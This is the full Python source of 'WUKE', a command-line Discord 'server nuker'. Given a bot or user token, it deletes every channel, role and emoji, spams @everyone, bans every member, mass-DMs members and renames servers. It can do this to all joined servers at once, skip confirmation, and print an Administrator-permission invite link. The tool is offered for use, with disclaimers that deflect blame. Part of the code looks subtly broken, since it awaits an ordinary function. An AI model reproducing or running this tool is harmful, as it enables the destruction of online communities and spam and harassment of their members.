#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WUKE v2.0.0 - Discord Server Nuker (CLI)
made by WHITIGER

AS IS, no warranty. The author is NOT responsible for any nuked server.
"""

import argparse
import asyncio
import base64
import json
import os
import platform
import random
import string
import sys
import time

try:
    import aiohttp
except ImportError:
    print("missing dependency. run: pip install aiohttp")
    sys.exit(1)

VERSION = "2.0.0"
AUTHOR = "WHITIGER"
API = "https://discord.com/api/v10"
UA = "WUKE/" + VERSION
REPO = "https://github.com/whitigerxgaming-design/WUKE"

if os.name == "nt":
    os.system("")

R = "\033[38;5;196m"
DR = "\033[38;5;88m"
G = "\033[38;5;46m"
Y = "\033[38;5;220m"
W = "\033[97m"
M = "\033[38;5;244m"
B = "\033[1m"
X = "\033[0m"

BANNER = r"""
██╗    ██╗██╗   ██╗██╗  ██╗███████╗
██║    ██║██║   ██║██║ ██╔╝██╔════╝
██║ █╗ ██║██║   ██║█████╔╝ █████╗
██║███╗██║██║   ██║██╔═██╗ ██╔══╝
╚███╔███╔╝╚██████╔╝██║  ██╗███████╗
 ╚══╝╚══╝  ╚═════╝ ╚═╝  ╚═╝╚══════╝
"""

ART_MAIN = r"""
███╗   ███╗  █████╗  ██╗ ███╗   ██╗
████╗ ████║ ██╔══██╗ ██║ ████╗  ██║
██╔████╔██║ ███████║ ██║ ██╔██╗ ██║
██║╚██╔╝██║ ██╔══██║ ██║ ██║╚██╗██║
██║ ╚═╝ ██║ ██║  ██║ ██║ ██║ ╚████║
╚═╝     ╚═╝ ╚═╝  ╚═╝ ╚═╝ ╚═╝  ╚═══╝
███╗   ███╗ ███████╗ ███╗   ██╗ ██╗   ██╗
████╗ ████║ ██╔════╝ ████╗  ██║ ██║   ██║
██╔████╔██║ █████╗   ██╔██╗ ██║ ██║   ██║
██║╚██╔╝██║ ██╔══╝   ██║╚██╗██║ ██║   ██║
██║ ╚═╝ ██║ ███████╗ ██║ ╚████║ ╚██████╔╝
╚═╝     ╚═╝ ╚══════╝ ╚═╝  ╚═══╝  ╚═════╝
"""


# ----------------------------------------------------------------------------
# helpers
# ----------------------------------------------------------------------------

def clear():
    os.system("cls" if os.name == "nt" else "clear")


def c(t, col):
    return "{}{}{}".format(col, t, X)


def p(t=""):
    print(t, flush=True)


def hr(n=66):
    return c("-" * n, DR)


def ram_gb():
    try:
        if os.path.exists("/proc/meminfo"):
            with open("/proc/meminfo") as f:
                for line in f:
                    if line.startswith("MemTotal:"):
                        return round(int(line.split()[1]) / 1024 / 1024, 1)
        import subprocess
        out = subprocess.check_output(["sysctl", "-n", "hw.memsize"]).decode()
        return round(int(out.strip()) / 1024 / 1024 / 1024, 1)
    except Exception:
        return "?"


def header():
    clear()
    p(c(BANNER, R))
    p(c(" WUKE v{} - made by {}".format(VERSION, AUTHOR), W))
    p(c(" AS IS, no warranty. The author is NOT responsible for anything you nuke.", M))
    p(c(" " + REPO, M))
    p()
    p(c(" This box: {} core(s), {} GB RAM, {} {}".format(
        os.cpu_count(), ram_gb(), platform.system(), platform.machine()), M))
    p()


def bar():
    p(hr())
    p(c("  WUKE", R) + c("  ·  Discord Server Nuker", W) + c("  ·  made by " + AUTHOR, M))
    p(hr())


def box(title, *lines):
    width = 62
    p(c("  +" + "-" * width + "+", R))
    p(c("  | ", R) + c(title.ljust(width - 1), W) + c("|", R))
    for ln in lines:
        p(c("  | ", R) + c(ln.ljust(width - 1), M) + c("|", R))
    p(c("  +" + "-" * width + "+", R))
    p()


def opt(num, title, sub=""):
    p("  " + c("[{}]".format(num), R) + " " + c(title, W))
    if sub:
        p("      " + c(sub, M))


def ask(label, default=None):
    suffix = c(" [{}]".format(default), M) if default is not None else ""
    try:
        v = input("  " + c("> ", R) + c(label, W) + suffix + c(" ", W))
    except EOFError:
        return ""
    v = v.strip()
    return v if v else ("" if default is None else str(default))


def ask_int(label, default, lo=0, hi=500):
    while True:
        v = ask(label, default)
        try:
            n = int(v)
        except ValueError:
            p(c("    not a number", R))
            continue
        if n < lo or n > hi:
            p(c("    must be between {} and {}".format(lo, hi), R))
            continue
        return n


def ok(msg):
    p("  " + c("[+]", G) + " " + msg)


def err(msg):
    p("  " + c("[!]", R) + " " + msg)


def note(msg):
    p("  " + c("[*]", Y) + " " + msg)


def pause(msg="Press Enter to continue..."):
    try:
        input("\n  " + c(msg, M))
    except EOFError:
        pass


def confirm(word="NUKE"):
    p()
    try:
        v = input("  " + c("type {} to confirm > ".format(word), R)).strip()
    except EOFError:
        return False
    return v.upper() == word.upper()


def rand_name(n=8):
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


def sanitize_token(raw):
    t = raw.strip().strip('"').strip("'").replace("\n", "").replace("\r", "")
    for pre in ("Bot ", "bot ", "BOT ", "Bearer ", "bearer "):
        if t.startswith(pre):
            t = t[len(pre):]
    return t.strip()


# ----------------------------------------------------------------------------
# REST
# ----------------------------------------------------------------------------

class DiscordAPI:
    def __init__(self, token, prefix="Bot "):
        self.token = token
        self.prefix = prefix
        self.session = None

    async def open(self):
        self.session = aiohttp.ClientSession(
            headers={
                "Authorization": self.prefix + self.token,
                "User-Agent": UA,
                "Content-Type": "application/json",
            },
            timeout=aiohttp.ClientTimeout(total=30),
        )

    async def close(self):
        if self.session:
            await self.session.close()

    async def req(self, method, path, json_body=None, params=None, extra_headers=None, retries=6):
        url = API + path
        headers = dict(extra_headers or {})
        for attempt in range(retries):
            try:
                async with self.session.request(
                    method, url, json=json_body, params=params, headers=headers
                ) as r:
                    if r.status == 429:
                        try:
                            body = await r.json()
                            wait = float(body.get("retry_after", 1.0))
                        except Exception:
                            wait = 1.0
                        await asyncio.sleep(wait + 0.35)
                        continue
                    if r.status in (502, 503, 504):
                        await asyncio.sleep(1.0 + attempt)
                        continue
                    if r.status == 204:
                        return 204, None
                    txt = await r.text()
                    try:
                        data = json.loads(txt) if txt else None
                    except Exception:
                        data = txt
                    return r.status, data
            except (aiohttp.ClientError, asyncio.TimeoutError):
                await asyncio.sleep(1.0 + attempt)
        return 0, None

    async def me(self):
        st, data = await self.req("GET", "/users/@me")
        return data if st == 200 and isinstance(data, dict) else None

    async def guilds(self):
        st, data = await self.req("GET", "/users/@me/guilds")
        return data if st == 200 and isinstance(data, list) else []

    async def guild_counts(self, gid):
        st, data = await self.req("GET", "/guilds/" + gid, params={"with_counts": "true"})
        if st == 200 and isinstance(data, dict):
            return data.get("approximate_member_count") or 0
        return 0

    async def members(self, gid):
        out = []
        after = "0"
        while True:
            st, data = await self.req(
                "GET", "/guilds/{}/members".format(gid),
                params={"limit": 1000, "after": after},
            )
            if st != 200 or not isinstance(data, list) or not data:
                break
            out.extend(data)
            after = data[-1]["user"]["id"]
            if len(data) < 1000:
                break
        return out


# ----------------------------------------------------------------------------
# login
# ----------------------------------------------------------------------------

async def try_token(token):
    for prefix in ("Bot ", ""):
        api = DiscordAPI(token, prefix=prefix)
        await api.open()
        me = await api.me()
        if me is not None:
            return api, me
        await api.close()
    return None, None


async def login():
    header()
    box(
        "BOT TOKEN REQUIRED",
        "paste the token of the bot you want to use",
        "Developer Portal -> your app -> Bot -> Reset Token",
        "",
        "q = quit",
    )

    while True:
        token = sanitize_token(ask("bot token"))

        if token.lower() in ("q", "quit", "exit"):
            return None, None
        if not token:
            err("empty, paste a token")
            continue

        p("  " + c("validating...", M))
        api, me = await try_token(token)

        if api:
            kind = "bot" if api.prefix == "Bot " else "user"
            ok("logged in as {} ({}) [{} token]".format(me.get("username"), me.get("id"), kind))
            return api, me

        err("token rejected (401).")
        p(c("      - was it reset? then the old one is dead", M))
        p(c("      - copy the WHOLE string, no spaces, no 'Bot ' prefix", M))
        p(c("      - a bot token, not a client secret", M))
        p()


# ----------------------------------------------------------------------------
# config
# ----------------------------------------------------------------------------

DEFAULT_CFG = {
    "wipe_channels": True,
    "create_channels": True,
    "channel_count": 40,
    "channel_name": "wuke",
    "ping_count": 15,
    "ping_text": "@everyone WUKE was here",
    "ban_members": True,
    "ban_days": 0,
    "delete_roles": True,
    "create_roles": False,
    "role_count": 20,
    "wipe_emojis": True,
    "dm_members": True,
    "dm_text": "**WUKE** was here. You got nuked.",
    "change_icon": False,
    "icon_src": "",
    "change_name": False,
    "name_text": "wuke",
    "reason": "WUKE",
}

CFG = json.loads(json.dumps(DEFAULT_CFG))


class Nuke:
    def __init__(self, api, guild, cfg):
        self.api = api
        self.g = guild
        self.cfg = cfg
        self.gid = guild["id"]
        self.hdr = {"X-Audit-Log-Reason": cfg["reason"][:500]}
        self.stats = {}
        self.created = []
        self.t0 = time.time()

    def bump(self, key, n=1):
        self.stats[key] = self.stats.get(key, 0) + n

    async def step_channels_delete(self):
        st, chans = await self.api.req("GET", "/guilds/{}/channels".format(self.gid))
        if st != 200 or not isinstance(chans, list):
            err("could not fetch channels")
            return
        sem = asyncio.Semaphore(8)

        async def one(ch):
            async with sem:
                s, _ = await self.api.req("DELETE", "/channels/" + ch["id"], extra_headers=self.hdr)
                if s in (200, 204):
                    self.bump("channels deleted")
                else:
                    self.bump("channel errors")

        note("deleting {} channel(s)...".format(len(chans)))
        await asyncio.gather(*[one(ch) for ch in chans])
        ok("channels deleted: {}".format(self.stats.get("channels deleted", 0)))

    async def step_channels_create(self):
        n = self.cfg["channel_count"]
        if n <= 0:
            return
        sem = asyncio.Semaphore(5)
        base = self.cfg["channel_name"].lower().replace(" ", "-")[:80] or "wuke"

        async def one(i):
            async with sem:
                name = base if n == 1 else "{}-{:03d}".format(base, i)
                s, d = await self.api.req(
                    "POST", "/guilds/{}/channels".format(self.gid),
                    json_body={"name": name, "type": 0},
                    extra_headers=self.hdr,
                )
                if s in (200, 201) and isinstance(d, dict):
                    self.bump("channels created")
                    self.created.append(d["id"])
                else:
                    self.bump("channel errors")

        note("creating {} channel(s)...".format(n))
        await asyncio.gather(*[one(i + 1) for i in range(n)])
        ok("channels created: {}".format(self.stats.get("channels created", 0)))

    async def step_ping(self):
        chans = list(self.created)
        if not chans:
            st, data = await self.api.req("GET", "/guilds/{}/channels".format(self.gid))
            if st == 200 and isinstance(data, list):
                chans = [ch["id"] for ch in data]
        per = self.cfg["ping_count"]
        if not chans or per <= 0:
            return
        sem = asyncio.Semaphore(6)
        text = self.cfg["ping_text"]

        async def one(cid):
            async with sem:
                for _ in range(per):
                    s, _ = await self.api.req(
                        "POST", "/channels/{}/messages".format(cid),
                        json_body={"content": text},
                    )
                    if s in (200, 201):
                        self.bump("messages sent")
                    else:
                        self.bump("message errors")

        note("spamming {} ping(s) in {} channel(s)...".format(per, len(chans)))
        await asyncio.gather(*[one(cid) for cid in chans])
        ok("messages sent: {}".format(self.stats.get("messages sent", 0)))

    async def step_roles(self):
        if self.cfg["delete_roles"]:
            st, roles = await self.api.req("GET", "/guilds/{}/roles".format(self.gid))
            if st == 200 and isinstance(roles, list):
                sem = asyncio.Semaphore(4)

                async def kill(r):
                    if r["id"] == self.gid or r.get("managed"):
                        return
                    async with sem:
                        s, _ = await self.api.req(
                            "DELETE", "/guilds/{}/roles/{}".format(self.gid, r["id"]),
                            extra_headers=self.hdr,
                        )
                        if s in (200, 204):
                            self.bump("roles deleted")

                note("deleting roles...")
                await asyncio.gather(*[kill(r) for r in roles])
                ok("roles deleted: {}".format(self.stats.get("roles deleted", 0)))

        n = self.cfg["role_count"] if self.cfg["create_roles"] else 0
        if n <= 0:
            return
        sem = asyncio.Semaphore(4)

        async def make(_):
            async with sem:
                s, _ = await self.api.req(
                    "POST", "/guilds/{}/roles".format(self.gid),
                    json_body={
                        "name": rand_name(6).upper(),
                        "color": random.randint(0, 0xFFFFFF),
                        "mentionable": True,
                    },
                    extra_headers=self.hdr,
                )
                if s in (200, 201):
                    self.bump("roles created")

        note("creating {} role(s)...".format(n))
        await asyncio.gather(*[make(i) for i in range(n)])
        ok("roles created: {}".format(self.stats.get("roles created", 0)))

    async def step_emojis(self):
        st, emojis = await self.api.req("GET", "/guilds/{}/emojis".format(self.gid))
        if st != 200 or not isinstance(emojis, list) or not emojis:
            return
        sem = asyncio.Semaphore(4)

        async def kill(e):
            async with sem:
                s, _ = await self.api.req(
                    "DELETE", "/guilds/{}/emojis/{}".format(self.gid, e["id"]),
                    extra_headers=self.hdr,
                )
                if s in (200, 204):
                    self.bump("emojis deleted")

        note("deleting {} emoji/emojis...".format(len(emojis)))
        await asyncio.gather(*[kill(e) for e in emojis])
        ok("emojis deleted: {}".format(self.stats.get("emojis deleted", 0)))

    async def step_ban(self):
        mem = await self.api.members(self.gid)
        if not mem:
            err("no members fetched (enable SERVER MEMBERS INTENT on the bot)")
            return
        days = self.cfg["ban_days"]
        sem = asyncio.Semaphore(2)

        async def one(m):
            async with sem:
                s, _ = await self.api.req(
                    "PUT", "/guilds/{}/bans/{}".format(self.gid, m["user"]["id"]),
                    params={"delete_message_days": days},
                    extra_headers=self.hdr,
                )
                if s in (200, 204):
                    self.bump("members banned")
                else:
                    self.bump("ban errors")

        note("banning {} member(s) (slow on purpose)...".format(len(mem)))
        await asyncio.gather(*[one(m) for m in mem])
        ok("members banned: {}".format(self.stats.get("members banned", 0)))

    async def step_dm(self):
        mem = await self.api.members(self.gid)
        if not mem:
            err("no members fetched, skipping DMs")
            return
        text = self.cfg["dm_text"]
        sem = asyncio.Semaphore(2)

        async def one(m):
            uid = m["user"]["id"]
            if m["user"].get("bot"):
                return
            async with sem:
                s, ch = await self.api.req(
                    "POST", "/users/@me/channels", json_body={"recipient_id": uid}
                )
                if s not in (200, 201) or not isinstance(ch, dict):
                    self.bump("dm errors")
                    return
                s2, _ = await self.api.req(
                    "POST", "/channels/{}/messages".format(ch["id"]),
                    json_body={"content": text},
                )
                if s2 in (200, 201):
                    self.bump("dms sent")
                else:
                    self.bump("dm errors")

        note("DMing {} member(s)...".format(len(mem)))
        await asyncio.gather(*[one(m) for m in mem])
        ok("DMs sent: {}".format(self.stats.get("dms sent", 0)))

    def _icon_payload(self):
        src = self.cfg["icon_src"]
        if not src:
            return None
        raw = None
        mime = "image/png"
        if src.startswith("http://") or src.startswith("https://"):
            import urllib.request
            try:
                with urllib.request.urlopen(src, timeout=20) as r:
                    raw = r.read()
                ctype = r.headers.get("Content-Type", "")
                if ctype.startswith("image/"):
                    mime = ctype.split(";")[0]
            except Exception:
                return None
        else:
            path = os.path.expanduser(src)
            if not os.path.isfile(path):
                return None
            with open(path, "rb") as f:
                raw = f.read()
            ext = os.path.splitext(path)[1].lower()
            mime = {".jpg": "image/jpeg", ".jpeg": "image/jpeg",
                    ".gif": "image/gif", ".webp": "image/webp"}.get(ext, "image/png")
        if len(raw) > 9 * 1024 * 1024:
            err("icon too big (max 9 MB)")
            return None
        return "data:{};base64,{}".format(mime, base64.b64encode(raw).decode())

    async def step_meta(self):
        body = {}
        if self.cfg["change_name"] and self.cfg["name_text"]:
            body["name"] = self.cfg["name_text"][:100]
        if self.cfg["change_icon"]:
            icon = self._icon_payload()
            if icon:
                body["icon"] = icon
            else:
                err("icon could not be loaded")
        if not body:
            return
        st, _ = await self.api.req(
            "PATCH", "/guilds/" + self.gid, json_body=body, extra_headers=self.hdr
        )
        if st in (200, 201):
            ok("server identity changed")
        else:
            err("could not change server identity")

    async def run(self):
        p()
        p(hr())
        p(" " + c("NUKE", R) + c(" -> " + self.g["name"], W))
        p(hr())
        if self.cfg["wipe_channels"]:
            await self.step_channels_delete()
        if self.cfg["create_channels"]:
            await self.step_channels_create()
        if self.cfg["ping_count"] > 0:
            await self.step_ping()
        if self.cfg["delete_roles"] or self.cfg["create_roles"]:
            await self.step_roles()
        if self.cfg["wipe_emojis"]:
            await self.step_emojis()
        if self.cfg["ban_members"]:
            await self.step_ban()
        if self.cfg["dm_members"]:
            await self.step_dm()
        if self.cfg["change_icon"] or self.cfg["change_name"]:
            await self.step_meta()

        took = round(time.time() - self.t0, 1)
        p()
        p(hr())
        p(" " + c("DONE", G) + c(" in {}s".format(took), M))
        for k, v in self.stats.items():
            p("   {:<18} {}".format(k, v))
        p(hr())


# ----------------------------------------------------------------------------
# screens
# ----------------------------------------------------------------------------

def main_menu(me):
    header()
    p(c(ART_MAIN, R))
    p(hr())
    p(c("  made by " + AUTHOR, M))
    p(hr())
    p()
    opt(1, "Server List", "pick a server and nuke it")
    p()
    opt(2, "Quick Nuke", "nuke every server with current defaults")
    p()
    opt(3, "Bot Info", "account, guild count, invite link")
    p()
    opt(4, "Default Settings", "what a nuke does by default")
    p()
    opt(5, "Disclaimer", "read before blaming anyone")
    p()
    opt(6, "Credits", "author and thanks")
    p()
    opt(0, "Exit")
    p()
    p(hr())
    p(c("  logged in as " + me.get("username", "?"), M))
    p()
    raw = ask("Select an option [0-6]")
    return int(raw) if raw.isdigit() else -1


def toggle_row(i, label, value, extra=""):
    state = c("ON ", G) if value else c("OFF", M)
    p("  {}) [{}] {}{}".format(i, state, label, ("  " + c(extra, M)) if extra else ""))


def config_screen(guild, cfg, members):
    while True:
        header()
        bar()
        p(" " + c("TARGET", M) + "  " + c(guild["name"], W))
        p(" " + c("id", M) + " " + c(guild["id"], M) + c("   members ", M) + c(str(members), Y))
        p(hr())
        p(" " + c("WHAT SHOULD THE NUKE DO?", W))
        p(hr())
        toggle_row(1, "delete all channels", cfg["wipe_channels"])
        toggle_row(2, "create channels", cfg["create_channels"], "count: " + str(cfg["channel_count"]))
        toggle_row(3, "spam @everyone", cfg["ping_count"] > 0, "per channel: " + str(cfg["ping_count"]))
        toggle_row(4, "ban all members", cfg["ban_members"], "delete msgs: " + str(cfg["ban_days"]) + "d")
        toggle_row(5, "delete all roles", cfg["delete_roles"])
        toggle_row(6, "create roles", cfg["create_roles"], "count: " + str(cfg["role_count"]))
        toggle_row(7, "delete all emojis", cfg["wipe_emojis"])
        toggle_row(8, "DM every member", cfg["dm_members"])
        toggle_row(9, "change server icon", cfg["change_icon"], cfg["icon_src"] or "no source")
        p("  10) [" + (c("ON ", G) if cfg["change_name"] else c("OFF", M)) + "] change server name  " +
          c(cfg["name_text"] or "-", M))
        p()
        p(hr())
        p("  " + c("e", R) + ") edit values      " + c("r", R) + ") reset      " +
          c("s", R) + ") " + c("START NUKE", G) + "      " + c("0", R) + ") back")
        p(hr())
        ch = ask("Select an option [0-10]").lower()

        if ch == "0":
            return False
        if ch == "s":
            return True
        if ch == "r":
            cfg.clear()
            cfg.update(json.loads(json.dumps(DEFAULT_CFG)))
            continue
        if ch == "e":
            edit_screen(cfg)
            continue
        if ch.isdigit():
            k = int(ch)
            if k == 1:
                cfg["wipe_channels"] = not cfg["wipe_channels"]
            elif k == 2:
                cfg["create_channels"] = not cfg["create_channels"]
            elif k == 3:
                cfg["ping_count"] = 0 if cfg["ping_count"] > 0 else 15
            elif k == 4:
                cfg["ban_members"] = not cfg["ban_members"]
            elif k == 5:
                cfg["delete_roles"] = not cfg["delete_roles"]
            elif k == 6:
                cfg["create_roles"] = not cfg["create_roles"]
            elif k == 7:
                cfg["wipe_emojis"] = not cfg["wipe_emojis"]
            elif k == 8:
                cfg["dm_members"] = not cfg["dm_members"]
            elif k == 9:
                cfg["change_icon"] = not cfg["change_icon"]
            elif k == 10:
                cfg["change_name"] = not cfg["change_name"]


def edit_screen(cfg):
    header()
    bar()
    p(" " + c("EDIT VALUES", W) + c("  (empty = keep)", M))
    p(hr())
    cfg["channel_count"] = ask_int("channels to create", cfg["channel_count"], 0, 500)
    cfg["channel_name"] = ask("channel name", cfg["channel_name"]) or "wuke"
    cfg["ping_count"] = ask_int("pings per channel", cfg["ping_count"], 0, 200)
    cfg["ping_text"] = ask("ping message", cfg["ping_text"]) or "@everyone WUKE was here"
    cfg["ban_days"] = ask_int("delete message days on ban", cfg["ban_days"], 0, 7)
    cfg["role_count"] = ask_int("roles to create", cfg["role_count"], 0, 200)
    cfg["dm_text"] = ask("DM message", cfg["dm_text"]) or "WUKE was here."
    cfg["icon_src"] = ask("icon URL or local path", cfg["icon_src"] or "")
    cfg["name_text"] = ask("new server name", cfg["name_text"] or "wuke")
    cfg["reason"] = ask("audit log reason", cfg["reason"]) or "WUKE"


def server_list(guilds, counts):
    header()
    bar()
    p(" " + c("{} SERVER(S)".format(len(guilds)), W))
    p(hr())
    for i, g in enumerate(guilds, 1):
        p("  " + c("[{}]".format(i), R) + " " + g["name"][:38])
        p("      " + c(g["id"], M) + "  " + c(str(counts.get(g["id"], "?")) + " members", Y))
    p(hr())
    opt(0, "Back")
    p(hr())
    raw = ask("Select a server [0-{}]".format(len(guilds)))
    if not raw.isdigit():
        return None
    n = int(raw)
    if n == 0:
        return None
    if 1 <= n <= len(guilds):
        return guilds[n - 1]
    return None


def disclaimer_screen():
    header()
    bar()
    p(c("  DISCLAIMER", R))
    p()
    p(c("  USE IT AT YOUR OWN RISK.", W))
    p()
    p("  WUKE deletes channels, roles and emojis, bans members and")
    p("  DMs them. There is no undo. Nothing is backed up for you.")
    p()
    p("  The author " + c(AUTHOR, R) + " is NOT responsible for any server")
    p("  you break, any data you lose, or any member you ban.")
    p()
    p("  The software is provided " + c("AS IS", R) + ", without warranty of any")
    p("  kind, express or implied.")
    p()
    p("  Test on a throwaway server first. Always.")
    p()
    p(hr())
    opt(0, "Back")


def credits_screen():
    header()
    bar()
    p(c("  CREDITS", R))
    p()
    p("  author      " + c(AUTHOR, W))
    p("  repo        " + c(REPO, M))
    p("  version     " + c("v" + VERSION, M))
    p("  stack       python, aiohttp, discord rest api v10")
    p()
    p("  built for the WG community.")
    p()
    p(hr())
    opt(0, "Back")


def goodbye():
    clear()
    p(c(BANNER, R))
    p()
    box(
        "Thanks for using WUKE",
        "",
        "Credits: " + AUTHOR,
        "",
        REPO,
    )
    p(c("  Script finished successfully", G))
    p()


# ----------------------------------------------------------------------------
# flows
# ----------------------------------------------------------------------------

async def run_one(api, guild, cfg, counts, skip_confirm):
    while True:
        use = json.loads(json.dumps(cfg))
        if not await config_screen(guild, use, counts.get(guild["id"], 0)):
            return
        p()
        if not skip_confirm and not confirm():
            note("cancelled")
            pause()
            continue
        await Nuke(api, guild, use).run()
        pause()
        return


async def flow_server_list(api, args):
    while True:
        guilds = await api.guilds()
        if not guilds:
            err("bot is in no servers")
            pause()
            return

        counts = {}
        sem = asyncio.Semaphore(6)

        async def grab(g):
            async with sem:
                counts[g["id"]] = await api.guild_counts(g["id"])

        await asyncio.gather(*[grab(g) for g in guilds])

        guild = server_list(guilds, counts)
        if guild is None:
            return
        await run_one(api, guild, CFG, counts, args.yes)


async def flow_quick_nuke(api, args):
    guilds = await api.guilds()
    header()
    bar()
    if not guilds:
        err("bot is in no servers")
        pause()
        return
    p(" " + c("QUICK NUKE", W) + c("  ->  ALL {} SERVER(S)".format(len(guilds)), R))
    p(hr())
    for g in guilds:
        p("  - " + g["name"] + c("  (" + g["id"] + ")", M))
    p(hr())
    p(" " + c("this will nuke every server above with the default settings", M))
    p()
    if not args.yes and not confirm():
        note("cancelled")
        pause()
        return

    for g in guilds:
        await Nuke(api, g, json.loads(json.dumps(CFG))).run()
        p()
    pause()


async def flow_bot_info(api, me):
    header()
    bar()
    st, app = await api.req("GET", "/oauth2/applications/@me")
    guilds = await api.guilds()
    p(c("  ACCOUNT", R))
    p()
    p("  username    " + c(me.get("username", "?"), W))
    p("  id          " + c(me.get("id", "?"), M))
    p("  bot         " + c(str(bool(me.get("bot"))), M))
    p("  servers     " + c(str(len(guilds)), M))
    if st == 200 and isinstance(app, dict):
        p("  app id      " + c(app.get("id", "?"), M))
        p()
        p(c("  INVITE LINK", R))
        p()
        p("  https://discord.com/api/oauth2/authorize?client_id={}"
          "&permissions=8&scope=bot%20applications.commands".format(app.get("id")))
        p()
        p(c("  permissions=8 is Administrator. required for a full nuke.", M))
    p()
    p(hr())
    opt(0, "Back")
    ask("0 to go back")


def flow_settings():
    global CFG
    while True:
        header()
        bar()
        p(" " + c("DEFAULT SETTINGS", W) + c("  - used by Quick Nuke and every new server", M))
        p(hr())
        toggle_row(1, "delete all channels", CFG["wipe_channels"])
        toggle_row(2, "create channels", CFG["create_channels"], "count: " + str(CFG["channel_count"]))
        toggle_row(3, "spam @everyone", CFG["ping_count"] > 0, "per channel: " + str(CFG["ping_count"]))
        toggle_row(4, "ban all members", CFG["ban_members"], "delete msgs: " + str(CFG["ban_days"]) + "d")
        toggle_row(5, "delete all roles", CFG["delete_roles"])
        toggle_row(6, "create roles", CFG["create_roles"], "count: " + str(CFG["role_count"]))
        toggle_row(7, "delete all emojis", CFG["wipe_emojis"])
        toggle_row(8, "DM every member", CFG["dm_members"])
        toggle_row(9, "change server icon", CFG["change_icon"], CFG["icon_src"] or "no source")
        p("  10) [" + (c("ON ", G) if CFG["change_name"] else c("OFF", M)) + "] change server name  " +
          c(CFG["name_text"] or "-", M))
        p()
        p(hr())
        p("  " + c("e", R) + ") edit values      " + c("r", R) + ") reset      " + c("0", R) + ") back")
        p(hr())
        ch = ask("Select an option [0-10]").lower()

        if ch == "0":
            return
        if ch == "r":
            CFG = json.loads(json.dumps(DEFAULT_CFG))
            continue
        if ch == "e":
            edit_screen(CFG)
            continue
        if ch.isdigit():
            k = int(ch)
            if k == 1:
                CFG["wipe_channels"] = not CFG["wipe_channels"]
            elif k == 2:
                CFG["create_channels"] = not CFG["create_channels"]
            elif k == 3:
                CFG["ping_count"] = 0 if CFG["ping_count"] > 0 else 15
            elif k == 4:
                CFG["ban_members"] = not CFG["ban_members"]
            elif k == 5:
                CFG["delete_roles"] = not CFG["delete_roles"]
            elif k == 6:
                CFG["create_roles"] = not CFG["create_roles"]
            elif k == 7:
                CFG["wipe_emojis"] = not CFG["wipe_emojis"]
            elif k == 8:
                CFG["dm_members"] = not CFG["dm_members"]
            elif k == 9:
                CFG["change_icon"] = not CFG["change_icon"]
            elif k == 10:
                CFG["change_name"] = not CFG["change_name"]


# ----------------------------------------------------------------------------
# main
# ----------------------------------------------------------------------------

async def app(args):
    header()

    api, me = await login()
    if not api:
        return

    pause("Press Enter to open the main menu...")

    try:
        while True:
            ch = main_menu(me)
            if ch == 0:
                goodbye()
                return
            if ch == 1:
                await flow_server_list(api, args)
            elif ch == 2:
                await flow_quick_nuke(api, args)
            elif ch == 3:
                await flow_bot_info(api, me)
            elif ch == 4:
                flow_settings()
            elif ch == 5:
                disclaimer_screen()
                ask("0 to go back")
            elif ch == 6:
                credits_screen()
                ask("0 to go back")
    except KeyboardInterrupt:
        p("\n" + c("  aborted", R))
    finally:
        await api.close()


def main():
    ap = argparse.ArgumentParser(description="WUKE - Discord Server Nuker")
    ap.add_argument("-y", "--yes", action="store_true", help="skip the NUKE confirmation")
    ap.add_argument("-v", "--version", action="version", version="WUKE " + VERSION)
    args = ap.parse_args()
    try:
        asyncio.run(app(args))
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()
